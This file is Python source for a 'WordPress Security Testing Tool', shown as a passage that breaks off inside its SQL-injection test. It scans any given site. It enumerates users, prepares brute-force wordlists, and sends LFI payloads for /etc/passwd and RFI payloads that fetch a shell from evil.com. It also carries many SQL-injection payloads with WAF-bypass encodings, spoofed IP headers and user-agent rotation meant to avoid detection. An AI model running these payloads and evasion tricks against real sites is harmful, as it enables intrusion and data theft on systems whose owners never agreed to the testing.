#!/usr/bin/env python3
"""
WordPress Security Testing Tool v4.0
Advanced Admin Panel Security Scanner
Enhanced with advanced bypass techniques and comprehensive testing
"""

import requests
import urllib.parse
import re
import os
import sys
import json
import time
import threading
import random
import hashlib
import base64
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
import colorama
from colorama import Fore, Style, Back
import dns.resolver
import socket
import ssl
import ipaddress
import uuid
import html

# Initialize colorama
colorama.init(autoreset=True)

class WordPressSecurityTester:
    def __init__(self, base_url, proxies=None, user_agent=None, delay=0.5, timeout=15):
        """
        Initialize WordPress Security Tester
        
        Args:
            base_url (str): Target WordPress site URL
            proxies (dict): Proxy configuration
            user_agent (str): Custom User-Agent
            delay (float): Delay between requests
            timeout (int): Request timeout
        """
        self.base_url = base_url.rstrip('/')
        self.proxies = proxies
        self.user_agent = user_agent or self.get_random_user_agent()
        self.delay = delay
        self.timeout = timeout
        self.session = requests.Session()
        self.lock = threading.Lock()
        
        # Suppress SSL warnings
        requests.packages.urllib3.disable_warnings()
        
        # WordPress paths
        self.wp_paths = {
            'login': '/wp-login.php',
            'admin': '/wp-admin/',
            'admin_post': '/wp-admin/admin-post.php',
            'admin_ajax': '/wp-admin/admin-ajax.php',
            'xmlrpc': '/xmlrpc.php',
            'rest_api': '/wp-json/wp/v2/',
            'rest_api_users': '/wp-json/wp/v2/users',
            'install': '/wp-admin/install.php',
            'upgrade': '/wp-admin/upgrade.php',
            'signup': '/wp-signup.php',
            'wp_cron': '/wp-cron.php',
            'trackback': '/wp-trackback.php',
            'load_scripts': '/wp-admin/load-scripts.php',
            'load_styles': '/wp-admin/load-styles.php',
            'config': '/wp-config.php'
        }
        
        # Results storage
        self.results = {
            "scan_info": {
                "target": self.base_url,
                "start_time": "",
                "end_time": "",
                "duration": 0
            },
            "wordpress_info": {
                "detected": False,
                "version": "",
                "plugins": [],
                "themes": [],
                "users": []
            },
            "security_tests": {
                "authentication_tests": [],
                "authorization_tests": [],
                "injection_tests": [],
                "information_disclosure": [],
                "misconfiguration_tests": [],
                "vulnerability_checks": []
            },
            "brute_force_results": {
                "attempts": 0,
                "successful_logins": [],
                "failed_logins": 0,
                "rate_limiting": False
            },
            "security_score": 0,
            "recommendations": [],
            "critical_issues": []
        }
        
        # Test counters
        self.stats = {
            "total_tests": 0,
            "passed": 0,
            "failed": 0,
            "warnings": 0,
            "critical": 0
        }
        
        # Wordlists
        self.username_list = []
        self.password_list = []
        self.proxy_list = []
        self.current_proxy_index = 0
        
        # Advanced bypass techniques
        self.bypass_techniques = [
            'Union Select',
            'Error Based',
            'Time Based',
            'Boolean Based',
            'Out-of-Band'
        ]
        
        # Output directories
        self.base_dir = os.path.dirname(os.path.abspath(__file__))
        self.output_dir = os.path.join(self.base_dir, "wp_security_results")
        self.reports_dir = os.path.join(self.output_dir, "reports")
        self.wordlists_dir = os.path.join(self.output_dir, "wordlists")
        self.logs_dir = os.path.join(self.output_dir, "logs")
        
        # Create directories
        for directory in [self.output_dir, self.reports_dir, self.wordlists_dir, self.logs_dir]:
            os.makedirs(directory, exist_ok=True)
        
        # Create default wordlists if not exist
        self.create_default_wordlists()
        
        # Session configuration
        self.session.headers.update({
            'User-Agent': self.user_agent,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'max-age=0'
        })
        
        if self.proxies:
            self.session.proxies.update(self.proxies)
        
        # Rate limiting protection
        self.request_count = 0
        self.last_request_time = time.time()
        
        print(f"{Fore.CYAN}[*] WordPress Security Tester v4.0 initialized{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[+] Target: {self.base_url}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[+] User Agent: {self.user_agent[:50]}...{Style.RESET_ALL}")
        print(f"{Fore.GREEN}[+] Output Directory: {self.output_dir}{Style.RESET_ALL}")
    
    def get_random_user_agent(self):
        """Get random User-Agent to avoid detection"""
        user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36 Edg/91.0.864.59',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.2 Safari/605.1.15',
            'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:89.0) Gecko/20100101 Firefox/89.0',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0'
        ]
        return random.choice(user_agents)
    
    def create_default_wordlists(self):
        """Create default wordlists for testing"""
        # Default usernames
        default_usernames = [
            'admin', 'administrator', 'wordpress', 'wpadmin', 'user', 'test',
            'editor', 'author', 'contributor', 'subscriber', 'manager',
            'superadmin', 'root', 'sysadmin', 'webadmin', 'siteadmin',
            'blogadmin', 'wp', 'admin1', 'administrator1', 'testuser',
            'demo', 'demo1', 'user1', 'user2', 'admin123', 'administrator123'
        ]
        
        username_file = os.path.join(self.wordlists_dir, "default_usernames.txt")
        if not os.path.exists(username_file):
            with open(username_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(default_usernames))
        
        # Common passwords
        common_passwords = [
            'admin', 'admin123', 'password', '123456', '12345678', '123456789',
            'password123', 'qwerty', 'abc123', 'letmein', 'welcome', 'monkey',
            'dragon', 'baseball', 'football', '123123', '1234567', '1234567890',
            'superman', '1qaz2wsx', 'qazwsx', 'qwertyuiop', 'asdfghjkl', 'zxcvbnm',
            'trustno1', 'hello', 'sunshine', 'master', 'passw0rd', 'password1',
            'admin@123', 'Admin@123', 'P@ssw0rd', 'P@ssword123', 'Wordpress@123',
            'admin1234', 'adminadmin', 'administrator123', 'wordpress123',
            'password1234', '1234', '12345', '123456a', 'qwerty123', 'adminadmin123'
        ]
        
        password_file = os.path.join(self.wordlists_dir, "default_passwords.txt")
        if not os.path.exists(password_file):
            with open(password_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(common_passwords))
        
        # Common admin paths
        admin_paths = [
            '/wp-admin/', '/admin/', '/administrator/', '/login/', '/wp-login.php',
            '/dashboard/', '/controlpanel/', '/adminpanel/', '/cp/', '/panel/',
            '/backend/', '/user/', '/account/', '/signin/', '/member/',
            '/wp-admin/admin.php', '/wp-admin/index.php', '/admin/index.php',
            '/admin/login.php', '/admin/admin.php', '/admin_area/', '/admin1/',
            '/admin2/', '/admin3/', '/admin4/', '/admin5/', '/usuarios/',
            '/usuario/', '/administrator/login.php', '/administrator/index.php'
        ]
        
        paths_file = os.path.join(self.wordlists_dir, "admin_paths.txt")
        if not os.path.exists(paths_file):
            with open(paths_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(admin_paths))
    
    def print_banner(self):
        """Display tool banner"""
        banner = f"""
{Fore.CYAN}{'='*80}
╔╦╗┬ ┬┌─┐┬─┐┌─┐┌─┐┬ ┬  ╔═╗┌─┐┌┬┐┌─┐┬─┐┌┬┐┌─┐┬─┐  ╔═╗┌─┐┬─┐┌─┐┌─┐┌┬┐┬┌─┐┌┐┌
 ║ ├─┤├─┤├┬┘│  ├─┤└┬┘  ║  │ │ ││├┤ ├┬┘ │ ├┤ ├┬┘  ╚═╗│  ├┬┘├─┤│   │ ││ ││││
 ╩ ┴ ┴┴ ┴┴└─└─┘┴ ┴ ┴   ╚═╝└─┘─┴┘└─┘┴└─ ┴ └─┘┴└─  ╚═╝└─┘┴└─┴ ┴└─┘ ┴ ┴└─┘┘└┘
{'='*80}
{Fore.YELLOW}WordPress Security Testing Tool v4.0 | Advanced Admin Panel Scanner
{Fore.GREEN}Enhanced with advanced bypass techniques and comprehensive testing
{Fore.CYAN}{'='*80}{Style.RESET_ALL}
        """
        print(banner)
    
    def print_test_header(self, test_name, description=""):
        """Print test header with styling"""
        print(f"\n{Fore.CYAN}{'━'*80}")
        print(f"🔍 {Fore.WHITE}{test_name}")
        if description:
            print(f"{Fore.YELLOW}   {description}")
        print(f"{Fore.CYAN}{'━'*80}{Style.RESET_ALL}")
    
    def print_result(self, level, message, url="", details=""):
        """
        Print test result with color coding
        
        Args:
            level (str): SUCCESS, WARNING, FAILED, CRITICAL, INFO
            message (str): Result message
            url (str): Test URL
            details (str): Additional details
        """
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        colors = {
            "SUCCESS": Fore.GREEN,
            "WARNING": Fore.YELLOW,
            "FAILED": Fore.RED,
            "CRITICAL": Fore.RED + Style.BRIGHT,
            "INFO": Fore.BLUE
        }
        
        symbols = {
            "SUCCESS": "✅",
            "WARNING": "⚠️",
            "FAILED": "❌",
            "CRITICAL": "🔥",
            "INFO": "ℹ️"
        }
        
        color = colors.get(level, Fore.WHITE)
        symbol = symbols.get(level, "•")
        
        # Update statistics
        with self.lock:
            self.stats["total_tests"] += 1
            if level == "SUCCESS":
                self.stats["passed"] += 1
            elif level == "WARNING":
                self.stats["warnings"] += 1
            elif level == "FAILED":
                self.stats["failed"] += 1
            elif level == "CRITICAL":
                self.stats["critical"] += 1
        
        # Format output
        result_line = f"{Fore.WHITE}[{timestamp}] {color}{symbol} {message}{Style.RESET_ALL}"
        
        if url:
            result_line += f"\n   {Fore.CYAN}📎 URL: {url}{Style.RESET_ALL}"
        
        if details:
            result_line += f"\n   {Fore.WHITE}📝 {details}{Style.RESET_ALL}"
        
        print(result_line)
        
        # Log to file
        self.log_to_file(level, message, url, details)
    
    def log_to_file(self, level, message, url="", details=""):
        """Log result to file"""
        log_file = os.path.join(self.logs_dir, f"scan_{datetime.now().strftime('%Y%m%d')}.log")
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        with open(log_file, 'a', encoding='utf-8') as f:
            log_entry = f"[{timestamp}] [{level}] {message}"
            if url:
                log_entry += f" | URL: {url}"
            if details:
                log_entry += f" | Details: {details}"
            f.write(log_entry + "\n")
    
    def safe_request(self, url, method="GET", data=None, params=None, headers=None, 
                    cookies=None, allow_redirects=False, timeout=None, files=None,
                    json_data=None, bypass_waf=False):
        """
        Safe HTTP request with rate limiting, error handling and WAF bypass techniques
        
        Args:
            url (str): Target URL
            method (str): HTTP method
            data (dict): POST data
            params (dict): URL parameters
            headers (dict): Custom headers
            cookies (dict): Cookies
            allow_redirects (bool): Follow redirects
            timeout (int): Request timeout
            files (dict): Files to upload
            json_data (dict): JSON data
            bypass_waf (bool): Use WAF bypass techniques
            
        Returns:
            Response object or None
        """
        # Rate limiting
        current_time = time.time()
        time_since_last = current_time - self.last_request_time
        
        if time_since_last < self.delay:
            time.sleep(self.delay - time_since_last)
        
        self.last_request_time = time.time()
        self.request_count += 1
        
        # Prepare request
        req_headers = self.session.headers.copy()
        if headers:
            req_headers.update(headers)
        
        if timeout is None:
            timeout = self.timeout
        
        # WAF bypass techniques
        if bypass_waf:
            # Add additional headers to bypass WAF
            req_headers.update({
                'X-Forwarded-For': f'127.0.0.{random.randint(1, 255)}',
                'X-Real-IP': f'192.168.1.{random.randint(1, 255)}',
                'X-Client-IP': f'10.0.0.{random.randint(1, 255)}',
                'CF-Connecting-IP': f'172.16.0.{random.randint(1, 255)}',
                'True-Client-IP': f'169.254.{random.randint(1, 255)}.{random.randint(1, 255)}',
                'X-Originating-IP': f'198.{random.randint(1, 255)}.{random.randint(1, 255)}.1'
            })
            
            # Randomize User-Agent
            req_headers['User-Agent'] = self.get_random_user_agent()
            
            # Add random cache-control
            req_headers['Cache-Control'] = random.choice([
                'no-cache', 'max-age=0', 'no-store', 'must-revalidate'
            ])
        
        try:
            if method.upper() == "POST":
                if files:
                    response = self.session.post(
                        url,
                        files=files,
                        headers=req_headers,
                        cookies=cookies,
                        allow_redirects=allow_redirects,
                        timeout=timeout,
                        verify=False,
                        proxies=self.proxies
                    )
                elif json_data:
                    response = self.session.post(
                        url,
                        json=json_data,
                        headers=req_headers,
                        cookies=cookies,
                        allow_redirects=allow_redirects,
                        timeout=timeout,
                        verify=False,
                        proxies=self.proxies
                    )
                else:
                    response = self.session.post(
                        url,
                        data=data,
                        params=params,
                        headers=req_headers,
                        cookies=cookies,
                        allow_redirects=allow_redirects,
                        timeout=timeout,
                        verify=False,
                        proxies=self.proxies
                    )
            elif method.upper() == "PUT":
                response = self.session.put(
                    url,
                    data=data,
                    headers=req_headers,
                    cookies=cookies,
                    allow_redirects=allow_redirects,
                    timeout=timeout,
                    verify=False,
                    proxies=self.proxies
                )
            elif method.upper() == "DELETE":
                response = self.session.delete(
                    url,
                    headers=req_headers,
                    cookies=cookies,
                    allow_redirects=allow_redirects,
                    timeout=timeout,
                    verify=False,
                    proxies=self.proxies
                )
            else:
                response = self.session.get(
                    url,
                    params=params,
                    headers=req_headers,
                    cookies=cookies,
                    allow_redirects=allow_redirects,
                    timeout=timeout,
                    verify=False,
                    proxies=self.proxies
                )
            
            return response
            
        except requests.exceptions.Timeout:
            self.print_result("WARNING", f"Request timeout after {timeout}s", url)
            return None
        except requests.exceptions.ConnectionError:
            self.print_result("WARNING", "Connection error", url)
            return None
        except requests.exceptions.TooManyRedirects:
            self.print_result("WARNING", "Too many redirects", url)
            return None
        except Exception as e:
            self.print_result("WARNING", f"Request error: {str(e)[:50]}", url)
            return None
    
    def detect_wordpress(self):
        """Detect if target is running WordPress"""
        self.print_test_header("WordPress Detection", "Checking if site uses WordPress")
        
        wp_indicators = [
            ('/wp-content/', 'wp-content directory'),
            ('/wp-includes/', 'wp-includes directory'),
            ('wp-json', 'REST API endpoint'),
            ('wp-admin', 'Admin interface'),
            ('WordPress', 'WordPress generator tag'),
            ('wp-embed.min.js', 'WordPress embed script'),
            ('wp-emoji-release.min.js', 'WordPress emoji script')
        ]
        
        response = self.safe_request(self.base_url)
        wp_detected = False
        
        if response:
            for indicator, description in wp_indicators:
                if indicator in response.text:
                    self.print_result("SUCCESS", f"WordPress indicator found: {description}", 
                                    self.base_url)
                    wp_detected = True
            
            # Check WordPress version
            version = self.extract_wordpress_version(response.text)
            if version:
                self.results["wordpress_info"]["version"] = version
                self.print_result("INFO", f"WordPress version detected: {version}", 
                                self.base_url)
        
        # Check common WordPress files
        wp_files = ['/wp-login.php', '/readme.html', '/license.txt', '/wp-signup.php']
        for wp_file in wp_files:
            file_url = self.base_url + wp_file
            file_response = self.safe_request(file_url)
            if file_response and file_response.status_code == 200:
                self.print_result("SUCCESS", f"WordPress file found: {wp_file}", file_url)
                wp_detected = True
        
        if wp_detected:
            self.results["wordpress_info"]["detected"] = True
            self.print_result("SUCCESS", "WordPress successfully detected", self.base_url)
            return True
        else:
            self.print_result("WARNING", "WordPress not detected or indicators hidden", 
                            self.base_url)
            return False
    
    def extract_wordpress_version(self, html):
        """Extract WordPress version from HTML"""
        patterns = [
            r'<meta name="generator" content="WordPress (\d+\.\d+(?:\.\d+)?)"',
            r'wp-embed\.js\?ver=(\d+\.\d+(?:\.\d+)?)',
            r'wp-includes/js/wp-embed\.min\.js\?ver=(\d+\.\d+(?:\.\d+)?)',
            r'content="WordPress (\d+\.\d+(?:\.\d+)?)"'
        ]
        
        for pattern in patterns:
            match = re.search(pattern, html)
            if match:
                return match.group(1)
        
        return None
    
    def test_login_page(self):
        """Test WordPress login page security"""
        self.print_test_header("Login Page Security", "Testing wp-login.php security features")
        
        login_url = self.base_url + self.wp_paths['login']
        
        # Test if login page exists
        response = self.safe_request(login_url)
        
        if not response:
            self.print_result("FAILED", "Login page not accessible", login_url)
            return False
        
        if response.status_code == 200:
            self.print_result("SUCCESS", "Login page accessible", login_url)
            
            # Check for security features
            security_checks = [
                ('rememberme', 'Remember me checkbox'),
                ('lostpassword', 'Lost password link'),
                ('wp-submit', 'Login submit button'),
                ('redirect_to', 'Redirect parameter'),
                ('testcookie', 'Test cookie check')
            ]
            
            for element, description in security_checks:
                if element in response.text:
                    self.print_result("INFO", f"Login feature found: {description}", login_url)
            
            # Check for error messages
            error_patterns = [
                r'class="(login_error|message)"',
                r'ERROR:',
                r'Invalid username',
                r'The password you entered'
            ]
            
            for pattern in error_patterns:
                if re.search(pattern, response.text, re.IGNORECASE):
                    self.print_result("INFO", "Error message patterns detected", login_url)
                    break
            
            # Check for brute force protection
            if 'too many times' in response.text.lower() or 'locked' in response.text.lower():
                self.print_result("SUCCESS", "Brute force protection detected", login_url)
                self.results["brute_force_results"]["rate_limiting"] = True
            else:
                self.print_result("WARNING", "No brute force protection detected", login_url)
            
            return True
        else:
            self.print_result("WARNING", f"Login page returned status {response.status_code}", 
                            login_url)
            return False
    
    def test_admin_panel_access(self):
        """Test admin panel accessibility"""
        self.print_test_header("Admin Panel Access", "Testing wp-admin directory security")
        
        admin_url = self.base_url + self.wp_paths['admin']
        
        response = self.safe_request(admin_url, allow_redirects=False)
        
        if response:
            if response.status_code == 302:
                location = response.headers.get('Location', '')
                if 'wp-login.php' in location:
                    self.print_result("SUCCESS", "Admin panel redirects to login (secured)", 
                                    admin_url)
                else:
                    self.print_result("WARNING", f"Admin panel redirects to: {location}", 
                                    admin_url)
            elif response.status_code == 200:
                # Check if admin panel is accessible without login
                admin_indicators = ['wp-admin', 'dashboard', 'admin-bar', 'admin-menu']
                if any(indicator in response.text for indicator in admin_indicators):
                    self.print_result("CRITICAL", "Admin panel accessible without authentication!", 
                                    admin_url, "CRITICAL VULNERABILITY: Admin panel is publicly accessible")
                    self.add_critical_issue("Admin panel accessible without authentication", admin_url)
                else:
                    self.print_result("SUCCESS", "Admin panel requires authentication", admin_url)
            elif response.status_code == 403:
                self.print_result("SUCCESS", "Admin panel blocked (403 Forbidden)", admin_url)
            elif response.status_code == 404:
                self.print_result("WARNING", "Admin panel not found (404)", admin_url)
            else:
                self.print_result("INFO", f"Admin panel returned status {response.status_code}", 
                                admin_url)
        else:
            self.print_result("WARNING", "Could not access admin panel", admin_url)
    
    def test_xmlrpc_interface(self):
        """Test XML-RPC interface for vulnerabilities"""
        self.print_test_header("XML-RPC Interface", "Testing XML-RPC.php for vulnerabilities")
        
        xmlrpc_url = self.base_url + self.wp_paths['xmlrpc']
        
        response = self.safe_request(xmlrpc_url)
        
        if response and response.status_code == 200:
            if 'XML-RPC server accepts POST requests only' in response.text:
                self.print_result("WARNING", "XML-RPC interface is enabled", xmlrpc_url,
                                "Potential DDoS/brute force vector")
                
                # Test pingback vulnerability
                pingback_payload = """<?xml version="1.0" encoding="iso-8859-1"?>
<methodCall>
<methodName>pingback.ping</methodName>
<params>
<param><value><string>http://evil.com</string></value></param>
<param><value><string>{}</string></value></param>
</params>
</methodCall>""".format(self.base_url)
                
                pingback_headers = {'Content-Type': 'text/xml'}
                pingback_response = self.safe_request(xmlrpc_url, method="POST", 
                                                     data=pingback_payload, 
                                                     headers=pingback_headers)
                
                if pingback_response and 'pingback' in pingback_response.text:
                    self.print_result("CRITICAL", "XML-RPC pingback enabled (SSRF vulnerability)", 
                                    xmlrpc_url, "CRITICAL: Allows Server-Side Request Forgery")
                    self.add_critical_issue("XML-RPC pingback vulnerability", xmlrpc_url)
                else:
                    self.print_result("SUCCESS", "XML-RPC pingback appears disabled", xmlrpc_url)
            else:
                self.print_result("SUCCESS", "XML-RPC appears disabled or modified", xmlrpc_url)
        else:
            self.print_result("SUCCESS", "XML-RPC not found or disabled", xmlrpc_url)
    
    def test_rest_api_security(self):
        """Test WordPress REST API security"""
        self.print_test_header("REST API Security", "Testing wp-json API endpoints")
        
        rest_url = self.base_url + self.wp_paths['rest_api']
        
        response = self.safe_request(rest_url)
        
        if response and response.status_code == 200:
            try:
                data = response.json()
                if 'namespace' in str(data):
                    self.print_result("WARNING", "REST API is publicly accessible", rest_url,
                                    "May expose sensitive information")
                    
                    # Test user enumeration
                    users_url = self.base_url + self.wp_paths['rest_api_users']
                    users_response = self.safe_request(users_url)
                    
                    if users_response and users_response.status_code == 200:
                        try:
                            users_data = users_response.json()
                            if isinstance(users_data, list) and len(users_data) > 0:
                                usernames = []
                                for user in users_data[:5]:  # Get first 5 users
                                    if 'slug' in user:
                                        usernames.append(user['slug'])
                                    elif 'name' in user:
                                        usernames.append(user['name'])
                                
                                if usernames:
                                    self.print_result("CRITICAL", 
                                                    f"User enumeration via REST API ({len(usernames)} users found)", 
                                                    users_url, f"Usernames: {', '.join(usernames)}")
                                    self.add_critical_issue("REST API user enumeration", users_url)
                                else:
                                    self.print_result("SUCCESS", "No user data exposed via REST API", 
                                                    users_url)
                        except:
                            self.print_result("INFO", "Could not parse user data from REST API", 
                                            users_url)
            except:
                self.print_result("INFO", "REST API accessible but response format unexpected", 
                                rest_url)
        else:
            self.print_result("SUCCESS", "REST API not found or requires authentication", rest_url)
    
    def test_directory_listing(self):
        """Test for directory listing vulnerabilities"""
        self.print_test_header("Directory Listing", "Checking for exposed directories")
        
        directories = [
            '/wp-content/uploads/',
            '/wp-content/plugins/',
            '/wp-content/themes/',
            '/wp-includes/',
            '/wp-admin/images/',
            '/wp-admin/css/',
            '/wp-admin/js/',
            '/backup/',
            '/backups/',
            '/backup.zip',
            '/backup.tar.gz',
            '/old/',
            '/temp/',
            '/tmp/',
            '/cache/',
            '/logs/'
        ]
        
        vulnerable_dirs = []
        
        for directory in directories:
            dir_url = self.base_url + directory
            response = self.safe_request(dir_url)
            
            if response and response.status_code == 200:
                # Check for directory listing indicators
                listing_indicators = [
                    'Index of',
                    'Parent Directory',
                    '<title>Index of',
                    'Directory listing for',
                    '[To Parent Directory]'
                ]
                
                if any(indicator in response.text for indicator in listing_indicators):
                    self.print_result("FAILED", f"Directory listing enabled: {directory}", dir_url)
                    vulnerable_dirs.append(dir_url)
                    self.results["security_tests"]["information_disclosure"].append(
                        f"Directory listing: {dir_url}"
                    )
                else:
                    self.print_result("SUCCESS", f"Directory listing disabled: {directory}", dir_url)
        
        if vulnerable_dirs:
            self.print_result("WARNING", f"Found {len(vulnerable_dirs)} directories with listing enabled",
                            "", "Consider disabling directory listing")
    
    def test_file_inclusion(self):
        """Test for Local/Remote File Inclusion vulnerabilities"""
        self.print_test_header("File Inclusion", "Testing for LFI/RFI vulnerabilities")
        
        # Advanced LFI payloads with bypass techniques
        lfi_payloads = [
            # Basic LFI
            '../../../../etc/passwd',
            '....//....//....//etc/passwd',
            '../etc/passwd',
            '..%2f..%2f..%2fetc%2fpasswd',
            '%2e%2e%2fetc%2fpasswd',
            
            # Windows paths
            '../../../../windows/win.ini',
            '../../../../boot.ini',
            '..\\..\\..\\..\\windows\\win.ini',
            
            # PHP filter wrappers
            'php://filter/convert.base64-encode/resource=../../../../etc/passwd',
            'php://filter/resource=../../../../etc/passwd',
            
            # Path truncation
            '/etc/passwd' + ('/' * 4096),
            '../../../../etc/passwd' + ('/' * 4096),
            
            # Null byte injection
            '../../../../etc/passwd%00',
            '../../../../etc/passwd\x00',
            
            # Double encoding
            '..%252f..%252f..%252fetc%252fpasswd',
            
            # UTF-8 encoding
            '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
            
            # Unicode
            '..%u2215..%u2215..%u2215etc%u2215passwd',
        ]
        
        # Test in common parameters with different endpoints
        test_params = ['file', 'page', 'load', 'include', 'path', 'doc', 'document', 'template', 'view']
        
        test_endpoints = [
            self.base_url + '/index.php',
            self.base_url + '/',
            self.base_url + '/wp-content/themes/twentytwentyone/index.php'
        ]
        
        for endpoint in test_endpoints:
            for param in test_params:
                for payload in lfi_payloads[:10]:  # Limit to first 10 for speed
                    test_url = f"{endpoint}?{param}={payload}"
                    response = self.safe_request(test_url, timeout=10)
                    
                    if response and response.status_code == 200:
                        # Check for file content indicators
                        if 'root:' in response.text or '[boot loader]' in response.text.lower():
                            self.print_result("CRITICAL", 
                                            f"Local File Inclusion vulnerability in parameter '{param}'",
                                            test_url, f"Payload: {payload}")
                            self.add_critical_issue(f"LFI vulnerability in parameter '{param}'", test_url)
                            return True
                        
                        # Check for PHP errors that might indicate LFI
                        if 'failed to open stream' in response.text.lower() or 'no such file' in response.text.lower():
                            self.print_result("WARNING",
                                            f"Possible LFI vulnerability in parameter '{param}'",
                                            test_url, f"Payload triggered error: {payload}")
        
        # Test RFI with external URLs
        rfi_payloads = [
            'http://evil.com/shell.txt',
            'http://evil.com/shell.txt?',
            'http://evil.com/shell.txt%00',
            '\\\\evil.com\\shell.txt',
            '//evil.com/shell.txt'
        ]
        
        for endpoint in test_endpoints:
            for param in test_params:
                for payload in rfi_payloads[:3]:  # Limit to first 3
                    test_url = f"{endpoint}?{param}={urllib.parse.quote(payload)}"
                    response = self.safe_request(test_url, timeout=5)
                    
                    if response and response.status_code == 200:
                        # Check for external content indicators
                        if 'evil.com' in response.text or 'hacked' in response.text.lower():
                            self.print_result("CRITICAL",
                                            f"Remote File Inclusion vulnerability in parameter '{param}'",
                                            test_url, f"Payload: {payload}")
                            self.add_critical_issue(f"RFI vulnerability in parameter '{param}'", test_url)
                            return True
        
        self.print_result("SUCCESS", "No LFI/RFI vulnerabilities detected")
        return False
    
    def test_sql_injection(self):
        """Test for SQL Injection vulnerabilities with advanced bypass techniques"""
        self.print_test_header("SQL Injection", "Testing for SQLi vulnerabilities with bypass techniques")
        
        # Advanced SQLi payloads with different bypass techniques
        sqli_payloads = [
            # Basic SQLi
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR 1=1 --",
            "admin' --",
            "' UNION SELECT null,version() --",
            "' AND sleep(5) --",
            
            # Time-based SQLi
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a) --",
            "' OR SLEEP(5) --",
            "'; WAITFOR DELAY '00:00:05' --",
            
            # Boolean-based SQLi
            "' AND 1=1 --",
            "' AND 1=2 --",
            "' OR IF(1=1,SLEEP(5),0) --",
            
            # Error-based SQLi
            "' AND ExtractValue(1,CONCAT(0x7e,version())) --",
            "' AND UpdateXML(1,CONCAT(0x7e,version()),1) --",
            
            # Union-based SQLi
            "' UNION SELECT 1,2,3,4,5 --",
            "' UNION SELECT null,null,null,null --",
            
            # WAF bypass techniques
            "'/**/OR/**/'1'='1",
            "'%0AOR%0A'1'='1",
            "'%09OR%09'1'='1",
            "'%0DOR%0D'1'='1",
            "'%20OR%20'1'='1",
            
            # Case variation
            "' Or '1'='1",
            "' oR '1'='1",
            "' OR '1'='1'/*",
            
            # Double encoding
            "%27%20OR%20%271%27%3D%271",
            "%2527%2520OR%2520%25271%2527%253D%25271",
            
            # Unicode bypass
            "%u0027%u0020OR%u0020%u00271%u0027%u003D%u00271",
            
            # SQL comments bypass
            "'/*!50000OR*/'1'='1",
            "'/**/OR/**/'1'='1'/**/--",
        ]
        
        # Test in common parameters with different endpoints
        test_params = ['id', 'post', 'page', 'cat', 'category', 'user', 'author', 's', 'search']
        
        test_endpoints = [
            self.base_url + '/',
            self.base_url + '/index.php',
            self.base_url + '/?p=1',
            self.base_url + '/?page_id=1'
        ]
        
        vulnerabilities_found = 0
        
        for endpoint in test_endpoints:
            for param in test_params:
                for payload_idx, payload in enumerate(sqli_payloads[:15]):  # Limit for speed
                    test_url = f"{endpoint}?{param}={urllib.parse.quote(payload)}"
                    
                    # Time-based detection
                    if 'sleep' in payload.lower() or 'SLEEP' in payload or 'WAITFOR' in payload:
                        start_time = time.time()
                        response = self.safe_request(test_url, timeout=10, bypass_waf=True)
                        response_time = time.time() - start_time
                        
                        if response:
                            if response_time > 5:
                                self.print_result("CRITICAL",
                                                f"Time-based SQL Injection in parameter '{param}'",
                                                test_url, f"Response time: {response_time:.2f}s | Payload: {payload}")
                                self.add_critical_issue(f"Time-based SQLi in parameter '{param}'", test_url)
                                vulnerabilities_found += 1
                                break  # Move to next parameter
                    
                    # Boolean/Error/Union based detection
                    else:
                        response = self.safe_request(test_url, timeout=10, bypass_waf=True)
                        
                        if response and response.status_code == 200:
                            # Check for error messages
                            error_indicators = [
                                'SQL syntax',
                                'MySQL',
                                'Database',
                                'Query failed',
                                'Syntax error',
                                'mysql_fetch',
                                'mysqli_fetch',
                                'pg_fetch',
                                'You have an error in your SQL syntax',
                                'Warning: mysqli',
                                'Microsoft OLE DB',
                                'ODBC Driver',
                                'PostgreSQL',
                                'SQLite',
                                'ORA-',
                                'Unclosed quotation mark'
                            ]
                            
                            for error in error_indicators:
                                if error in response.text:
                                    self.print_result("CRITICAL", 
                                                    f"SQL Injection vulnerability in parameter '{param}'",
                                                    test_url, f"Payload: {payload} | Error: {error}")
                                    self.add_critical_issue(f"SQLi vulnerability in parameter '{param}'", test_url)
                                    vulnerabilities_found += 1
                                    return True
                            
                            # Check for union injection results
                            if 'union' in payload.lower() and ('1' in response.text or '2' in response.text):
                                if len(response.text) < 10000:  # Not too large
                                    self.print_result("CRITICAL",
                                                    f"Union-based SQL Injection in parameter '{param}'",
                                                    test_url, f"Payload: {payload}")
